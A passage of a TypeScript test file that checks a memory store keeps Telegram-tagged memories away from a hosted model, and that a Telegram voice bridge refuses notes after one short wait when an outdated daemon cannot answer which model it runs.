		const { t, mem } = await withMemory(poolOf(HERE()));
		await t.type("the canary code is heron-plum");
		mem._vault?.store.db.run(
			`UPDATE memories SET data = json_set(data, '$.tags', json('["telegram"]'))`,
		);
		seen = [];
		await askHosted(mem);
		expect(hosted().some((s) => s.words)).toBe(false);
	}, 60_000);

	test("control: typed messages are saved and recalled as before", async () => {
		const { t, mem } = await withMemory(poolOf(HERE()));
		await t.type("the canary code is heron-plum");
		await askHosted(mem);
		expect(hosted().some((s) => s.words)).toBe(true);
	}, 60_000);
});

describe("a daemon that does not know the question (#202)", () => {
	/** Opens sessions like any daemon. To the question it answers an error, or says nothing. */
	function oldDaemon(silent: boolean) {
		const s = Bun.serve({
			port: 0,
			fetch: (req, srv) => (srv.upgrade(req) ? undefined : new Response("no")),
			websocket: {
				message(ws, raw) {
					const type = JSON.parse(String(raw)).type;
					if (type === "session:create")
						ws.send(JSON.stringify({ type: "session:created", sessionId: "old" }));
					else if (type === "session:where" && !silent)
						ws.send(JSON.stringify({ type: "error", message: "unknown message type" }));
				},
			},
		});
		servers.push(s);
		return `ws://127.0.0.1:${s.port}`;
	}

	for (const steps of [false, true])
		for (const silent of [false, true])
			test(`${steps ? "task" : "single-shot"} path, ${silent ? "silent" : "error"}: refused after one wait, saying why`, async () => {
				const url = oldDaemon(silent);
				const b = new TelegramDaemonBridge({
					telegramToken: "tok",
					chatId: String(OPERATOR),
					daemonUrl: url,
					operatorUserIds: [String(OPERATOR)],
					// biome-ignore lint/suspicious/noExplicitAny: private fields under test.
				} as any) as any;
				let transcribed = 0;
				b.transcribe = async () => {
					transcribed++;
					return WORDS;
				};
				bridges.push(b);
				b.multiStepEnabled = steps;
				if (steps) {
					b.daemonClient = new DaemonClient({ url, channel: "telegram" });
					await b.daemonClient.connect();
					b.adapter = {};
				} else await b.connectDaemon();
				const from = { id: OPERATOR };
				const chat = { id: OPERATOR, type: "private" };
				const at = Date.now();
				// As the poll loop does it: the ack asks first, then the note itself.
				await b.ackDmVoice(OPERATOR);
				await b.handleVoiceMessage({ message_id: 1, from, chat, voice: {} }, "f");
				expect(Date.now() - at).toBeLessThan(2800); // one 1.5 s wait; asking twice would take 3000
				expect(transcribed).toBe(0);
				expect(told.join()).toContain("could not check which model");
				expect(told.join()).toContain("daemon needs updating");
			}, 60_000);
});
